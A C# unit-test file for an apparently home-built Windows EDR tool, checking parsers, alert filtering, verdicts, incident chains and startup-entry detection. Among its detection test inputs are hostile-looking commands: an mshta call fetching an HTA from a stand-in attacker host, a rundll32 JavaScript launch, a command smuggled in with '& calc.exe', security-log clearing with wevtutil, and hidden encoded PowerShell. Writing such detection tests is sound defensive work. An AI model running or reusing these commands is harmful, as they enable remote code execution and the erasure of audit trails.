using System.Text.Json.Nodes;
using Edr.Core;
using Edr.Engine;
using Xunit;

namespace Edr.Core.Tests;

public class SimplerUiTests
{
    private static Rec R(string json) => new((JsonObject)JsonNode.Parse(json)!);

    private const string WingetOutput = """
        Name                                                         Id                                     Version       Available     Source
        --------------------------------------------------------------------------------------------------------------------------------------
        7-Zip 26.05 (x64)                                            7zip.7zip                              26.05         26.06         winget
        Microsoft Visual C++ v14 Redistributable (x64) - 14.51.36247 Microsoft.VCRedist.2015+.x64           14.51.36247.0 14.52.37029.0 winget
        Notepad++ (64-bit x64)                                       Notepad++.Notepad++                    8.9.8.1       8.9.9.1       winget
        3 upgrades available.
        """;

    [Fact]
    public void Winget_output_is_parsed_and_plus_signs_are_valid_ids()
    {
        var apps = WingetParser.Parse(WingetOutput.Split('\n'));
        Assert.Equal(3, apps.Count);
        Assert.Equal("Microsoft.VCRedist.2015+.x64", apps[1].Id);
        Assert.Equal("8.9.9.1", apps[2].Latest);
        Assert.All(apps, a => Assert.True(ActionBuilder.IsValidWingetId(a.Id), a.Id));
        Assert.False(ActionBuilder.IsValidWingetId("--source msstore"));
        Assert.False(ActionBuilder.IsValidWingetId("a b"));
        var evs = WingetParser.ToEvents(apps, new DateTime(2026, 11, 13, 10, 0, 0));
        Assert.Equal("app-7zip.7zip", evs[0].S("id"));
    }

    [Fact]
    public void Live_winget_output_with_crlf_and_spinner_is_parsed()
    {
        var lf = WingetOutput.Replace("\r\n", "\n");
        var live = "   - \r   \\ \r" + lf.Replace("\n", "\r\n");
        Assert.Equal(3, WingetParser.Parse(live.Split('\n')).Count);
        Assert.Equal(3, WingetParser.Parse(lf.Split('\n')).Count);
    }

    [Fact]
    public void Osv_no_package_sources_is_nothing_found_and_installed_packages_are_read()
    {
        var none = OsvParser.Outcome(new Edr.Core.Native.Sandbox.Result(true, 128, "No package sources found, --help for usage information.", ""));
        Assert.Null(none.Problem);
        Assert.Contains("--x-plugins", OsvParser.Args(@"C:\py"));
        var noisy = "Scanning dir C:\\py\nNeither CPE nor PURL found for package: {BOMRef:pkg:pypi/pillow@13.0.0 MIMEType: Type:library}\n{\n  \"results\": []\n}\n";
        var found = OsvParser.Outcome(new Edr.Core.Native.Sandbox.Result(true, 1, noisy, ""));
        Assert.Null(found.Problem);
        Assert.NotNull(found.Report);
    }

    [Fact]
    public void Built_in_benign_events_are_dropped()
    {
        var sys32 = EdrPaths.System32;
        Assert.NotNull(Detection.BuiltInBenign("Code injected into LSASS", 8, $@"{sys32}\csrss.exe", "Injected into: lsass", ""));
        Assert.Null(Detection.BuiltInBenign("Code injected into LSASS", 8, @"C:\Users\x\evil.exe", "Injected into: lsass", ""));
        Assert.NotNull(Detection.BuiltInBenign("regsvr32/rundll32 script abuse", 1, $@"{sys32}\rundll32.exe",
            $@"{sys32}\rundll32.exe url,OpenURL https://claude.com/cai/oauth/authorize?code=true&x=1", ""));
        Assert.Null(Detection.BuiltInBenign("regsvr32/rundll32 script abuse", 1, $@"{sys32}\rundll32.exe",
            $@"{sys32}\rundll32.exe javascript:""\..\mshtml,RunHTMLApplication "";alert(1)", ""));
        Assert.Null(Detection.BuiltInBenign("regsvr32/rundll32 script abuse", 1, $@"{sys32}\rundll32.exe",
            $@"{sys32}\rundll32.exe url.dll,OpenURL https://a.example/x & calc.exe", ""));
        Assert.NotNull(Detection.BuiltInBenign("Startup entry added or changed (Run key)", 12, $@"{sys32}\runonce.exe", @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\x", "DeleteValue"));
        Assert.Null(Detection.BuiltInBenign("Startup entry added or changed (Run key)", 13, @"C:\x\a.exe", @"HKLM\...\Run\x = a.exe", "SetValue"));
        Assert.NotNull(Detection.BuiltInBenign("Event log cleared", 1, @"C:\tools\rg.exe", "rg -i \"Clear-EventLog\" C:\\src", ""));
        Assert.Null(Detection.BuiltInBenign("Event log cleared", 1, $@"{sys32}\wevtutil.exe", "wevtutil cl Security", ""));
    }

    [Fact]
    public void Sha256_detail_allows_match_one_exact_command_line()
    {
        var cmd = "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoProfile -EncodedCommand AAAA";
        var h = Detection.Sha256Of(cmd);
        Assert.True(Detection.DetailMatches(cmd, h, "sha256"));
        Assert.False(Detection.DetailMatches(cmd + "B", h, "sha256"));
        Assert.True(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "realtime", ["rule"] = "Encoded PowerShell command", ["image"] = @"*\pwsh.exe", ["detail"] = h, ["match"] = "sha256" }));
        Assert.False(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "realtime", ["rule"] = "*", ["detail"] = "abc", ["match"] = "sha256" }));
        Assert.False(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "realtime", ["rule"] = "*", ["detail"] = "abcdef", ["match"] = "regex" }));
        var sig = new JsonObject { ["action"] = "exclude", ["blade"] = "sigma", ["title"] = "PowerShell Base64 Encoded FromBase64String Cmdlet", ["image"] = @"*\pwsh.exe", ["detail"] = h, ["match"] = "sha256" };
        Assert.True(PatternRules.IsValidOp(sig));
        var allow = new JsonObject { ["title"] = "PowerShell Base64 Encoded FromBase64String Cmdlet", ["image"] = @"*\pwsh.exe", ["detail"] = h, ["match"] = "sha256" };
        Assert.NotNull(Detection.SigmaExcluded([allow], "PowerShell Base64 Encoded FromBase64String Cmdlet", "", NoSigners.Instance, @"C:\Program Files\PowerShell\7\pwsh.exe", cmd));
        Assert.Null(Detection.SigmaExcluded([allow], "PowerShell Base64 Encoded FromBase64String Cmdlet", "", NoSigners.Instance, @"C:\Program Files\PowerShell\7\pwsh.exe", cmd + " x"));
        Assert.False(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "sigma", ["title"] = "*" }));
        Assert.True(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "sigma", ["title"] = "*", ["image"] = @"C:\Dev\*" }));
    }

    [Fact]
    public void Claude_profile_matches_its_parser_by_fingerprint_without_a_parent()
    {
        var claude = Profiles.Get("claude-code")!;
        var entry = claude.Entries.First(e => e.Match == "sha256" && e.List == "realtime");
        Assert.Equal(Profiles.ClaudeParserSha256, entry.Detail);
        Assert.DoesNotContain(claude.Entries, e => e.Detail.EndsWith("...", StringComparison.Ordinal));
    }

    [Fact]
    public void Trusted_folder_is_offered_only_for_project_folders()
    {
        Assert.Equal(@"C:\Dev\", ActionBuilder.DevFolderOf(@"C:\Dev\FreeSnip\bin\testhost.exe"));
        Assert.Null(ActionBuilder.DevFolderOf($@"{EdrPaths.SystemRoot}\System32\cmd.exe"));
        Assert.Null(ActionBuilder.DevFolderOf($@"{EdrPaths.ProgramFiles}\App\a.exe"));
        Assert.Null(ActionBuilder.DevFolderOf($@"{EdrPaths.ProfilesRoot}\bob\AppData\Local\Temp\a.exe"));
        Assert.Equal($@"{EdrPaths.ProfilesRoot}\bob\source\", ActionBuilder.DevFolderOf($@"{EdrPaths.ProfilesRoot}\bob\source\repos\x\a.exe"));
        foreach (var op in ActionBuilder.TrustFolderOps(@"C:\Dev\")) Assert.True(PatternRules.IsValidOp(op), op.ToJsonString());
    }

    [Fact]
    public void Verdicts_put_only_unusual_or_critical_items_in_needs_you()
    {
        static string? Unsigned(string _) => null;
        var crit = R("""{"blade":"realtime","severity":"Critical","title":"LSASS memory dump","process":"C:\\x\\a.exe"}""");
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(crit, 1, false, Unsigned).Verdict);
        var low = R("""{"blade":"realtime","severity":"Low","title":"Executable launched from Downloads","process":"C:\\x\\a.exe"}""");
        Assert.Equal(Verdicts.Info, Verdicts.Of(low, 1, false, Unsigned).Verdict);
        var audit = R("""{"blade":"defender","severity":"Medium","kind":"cfa-audit","title":"x"}""");
        Assert.Equal(Verdicts.Info, Verdicts.Of(audit, 1, false, Unsigned).Verdict);
        var runKey = R("""{"blade":"realtime","severity":"Medium","rule":"Startup entry added or changed (Run key)","process":"C:\\dev\\testhost.exe"}""");
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(runKey, 1, false, Unsigned).Verdict);
        Assert.Equal(Verdicts.ProbablyFine, Verdicts.Of(runKey, 40, false, Unsigned).Verdict);
        var signed = R("""{"blade":"realtime","severity":"High","rule":"Encoded PowerShell command","process":"C:\\Program Files\\PowerShell\\7\\pwsh.exe","parent":"C:\\Program Files\\Vendor\\app.exe"}""");
        Assert.Equal(Verdicts.ProbablyFine, Verdicts.Of(signed, 1, false, p => p.Contains("Vendor") ? "Vendor Inc" : "Microsoft Corporation").Verdict);
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(signed, 1, false, p => p.Contains("pwsh") ? "Microsoft Corporation" : null).Verdict);
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(low, 1, true, Unsigned).Verdict);
    }

    [Fact]
    public void Plain_titles_and_chain_explain_in_simple_words()
    {
        var e = R("""{"blade":"realtime","severity":"High","rule":"Encoded PowerShell command","title":"Encoded PowerShell command","process":"C:\\Program Files\\PowerShell\\7\\pwsh.exe","parent":"C:\\a\\python.exe","ancestors":["C:\\a\\ide.exe"],"sysmonId":1,"pid":"10","parentPid":"9","detail":"pwsh -NoProfile -enc SQBFAFgA"}""");
        Assert.Equal("PowerShell ran a hidden (encoded) command", Plain.Title(e));
        var chain = IncidentChain.Build(e);
        Assert.Equal(["process", "process", "process", "command", "goal", "outcome"], chain.Select(n => n.Kind).ToArray());
        Assert.Equal("ide.exe", chain[0].Title);
        Assert.Contains("IEX", chain[3].Note);
        Assert.Contains("not blocked", chain[^1].Title);
        var sig = R("""{"blade":"sigma","title":"External Remote SMB Logon from Public IP"}""");
        Assert.Equal("Someone signed in from the internet", Plain.Title(sig));
        var prompt = ExplainPrompt.Build(e, DateTimeOffset.Now);
        Assert.Contains("CHAIN OF EVENTS", prompt);
        Assert.Contains("SHOULD I WORRY", prompt);
    }

    [Fact]
    public void The_same_story_from_two_parts_becomes_one_row()
    {
        var cmd = "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoProfile -EncodedCommand QQBCAEMA";
        var inputs = new EdrInputs();
        inputs.Events.Add(R($$"""{"id":"a1","time":"2026-11-13 10:00:00","blade":"realtime","severity":"High","rule":"Encoded PowerShell command","title":"Encoded PowerShell command","process":"C:\\Program Files\\PowerShell\\7\\pwsh.exe","parent":"C:\\x\\tool.exe","sysmonId":1,"detail":{{System.Text.Json.JsonSerializer.Serialize(cmd, JsonCtx.Default.String)}}}"""));
        inputs.Events.Add(R($$"""{"id":"s1","time":"2026-11-13 11:00:00","blade":"sigma","severity":"High","title":"PowerShell Base64 Encoded FromBase64String Cmdlet","process":"C:\\Program Files\\PowerShell\\7\\pwsh.exe","detail":{{System.Text.Json.JsonSerializer.Serialize("Cmdline: " + cmd + " ¦ Proc: C:\\Program Files\\PowerShell\\7\\pwsh.exe", JsonCtx.Default.String)}}}"""));
        inputs.Events.Add(R("""{"id":"w1","time":"2026-11-13 09:00:00","blade":"wail2ban","kind":"login","severity":"High","title":"Successful login as PC\\me from 203.0.113.9 (public internet)","ip":"203.0.113.9","user":"PC\\me"}"""));
        inputs.Events.Add(R("""{"id":"s2","time":"2026-11-13 11:00:00","blade":"sigma","severity":"High","title":"External Remote SMB Logon from Public IP","process":"PC","detail":"Type: 3 - NETWORK ¦ SrcIP: 203.0.113.9 ¦ TgtUser: me"}"""));
        var m = new ModelBuilder(inputs, NoSigners.Instance).Build();
        Assert.Empty(m.Sec["sigma"].Rows[0]);
        var live = Assert.Single(m.Sec["edr"].Rows[0]);
        Assert.Single(live.Related);
        Assert.Contains("Windows log check", live.SeenBy);
        var login = m.Sec["wail2ban"].Rows[0].Single(r => r.Kind == "event");
        Assert.Equal("s2", Assert.Single(login.Related).S("id"));
        Assert.True(login.Pinned);
        Assert.Contains(login, m.NeedsYou);
    }

    [Fact]
    public void Exposure_reports_only_listening_ports_open_to_other_networks()
    {
        var rdpAny = Sweep.ParseRule("v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=3389|Name=Remote Desktop - User Mode (TCP-In)|");
        var smbLocal = Sweep.ParseRule("v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|Profile=Private|LPort=445|RA4=LocalSubnet|RA6=LocalSubnet|Name=SMB local|");
        var smbPublic = Sweep.ParseRule("v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|Profile=Public|LPort=445|Name=SMB public|");
        Assert.Equal(["Domain", "Private", "Public"], Sweep.Exposure([3389], [rdpAny]).Single()["profiles"]!.GetValue<string>().Split(", "));
        Assert.Empty(Sweep.Exposure([445], [smbLocal]));
        Assert.Equal("High", Sweep.Exposure([445], [smbPublic]).Single()["severity"]!.GetValue<string>());
        Assert.Empty(Sweep.Exposure([], [rdpAny, smbPublic]));
        Assert.True(Sweep.PortMatches(["5000-6000"], 5985));
    }

    [Fact]
    public void Startup_check_reads_commands_and_spots_tricks()
    {
        Assert.Equal(@"C:\Program Files\App\app.exe", Sweep.ExeOf("\"C:\\Program Files\\App\\app.exe\" --autorun"));
        Assert.Equal(@"C:\Users\x\AppData\Roaming\a.dll", Sweep.ExeOf(@"rundll32.exe C:\Users\x\AppData\Roaming\a.dll,Start"));
        Assert.NotNull(Sweep.SuspiciousCommand("powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"));
        Assert.NotNull(Sweep.SuspiciousCommand(@"C:\Users\Public\x.exe"));
        Assert.NotNull(Sweep.SuspiciousCommand("mshta.exe https://evil.example/a.hta"));
        Assert.Null(Sweep.SuspiciousCommand("\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background"));
        Assert.Equal($@"{EdrPaths.SystemRoot}\System32\drivers\x.sys", Sweep.NormalizeServicePath(@"\SystemRoot\System32\drivers\x.sys"));
        Assert.False(Sweep.IsBinary(@"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\Microsoft Outlook.lnk"));
        Assert.True(Sweep.IsBinary(@"C:\x\a.EXE"));
        var lnk = Path.Combine(Path.GetTempPath(), $"freeedr-test-{Guid.NewGuid():N}.lnk");
        File.WriteAllBytes(lnk, [0x4C, 0, 0, 0, .. System.Text.Encoding.Unicode.GetBytes(@"C:\Users\x\AppData\Roaming\evil.exe"), 0, 0]);
        try { Assert.Equal(@"C:\Users\x\AppData\Roaming\evil.exe", Sweep.LnkTarget(lnk)); } finally { File.Delete(lnk); }
    }

    [Fact]
    public void Vulnerabilities_are_one_row_per_package_with_the_highest_fix()
    {
        var inputs = new EdrInputs
        {
            Cve = R("""
              {"scanned":"2026-11-13T12:00:00","items":[
              {"id":"A","cve":"CVE-1","package":"pillow","version":"12.1.1","fixed":"12.2.0","severity":"High","path":"C:/py/Lib/site-packages/pillow-12.1.1.dist-info/METADATA"},
              {"id":"B","cve":"CVE-2","package":"pillow","version":"12.1.1","fixed":"13.0.0","severity":"Critical","path":"C:/py/Lib/site-packages/pillow-12.1.1.dist-info/METADATA"},
              {"id":"C","cve":"CVE-3","package":"idna","version":"3.10","fixed":"3.15","severity":"Medium","path":"C:/py/Lib/site-packages/idna-3.10.dist-info/METADATA"}]}
              """),
        };
        var rows = new ModelBuilder(inputs, NoSigners.Instance).Build().Sec["cve"].Rows[0];
        Assert.Equal(2, rows.Count);
        var pil = rows.Single(r => r.Entry!.S("package") == "pillow");
        Assert.Equal("13.0.0", pil.Entry!.S("fixed"));
        Assert.Equal(2, pil.Entry.I("holes"));
        Assert.Equal(2, pil.Related.Count);
        Assert.Equal("Critical", pil.Entry.S("severity"));
    }

    [Fact]
    public void New_default_profiles_are_offered_once()
    {
        var offered = new HashSet<string>(Profiles.All.Select(p => p.Id));
        Assert.Empty(Profiles.NewDefaults(offered));
        Assert.All(Profiles.NewDefaults(new HashSet<string>()), p => Assert.True(p.Default));
        Assert.DoesNotContain("profilesOffered", EdrConfig.UserDefaults().Select(kv => kv.Key));
        var c = EdrConfig.FromJson(new JsonObject { ["profilesOffered"] = new JsonArray("edge", "chrome") });
        Assert.Equal(["edge", "chrome"], c.ProfilesOffered);
    }
}

[System.Text.Json.Serialization.JsonSerializable(typeof(string))]
internal partial class JsonCtx : System.Text.Json.Serialization.JsonSerializerContext;
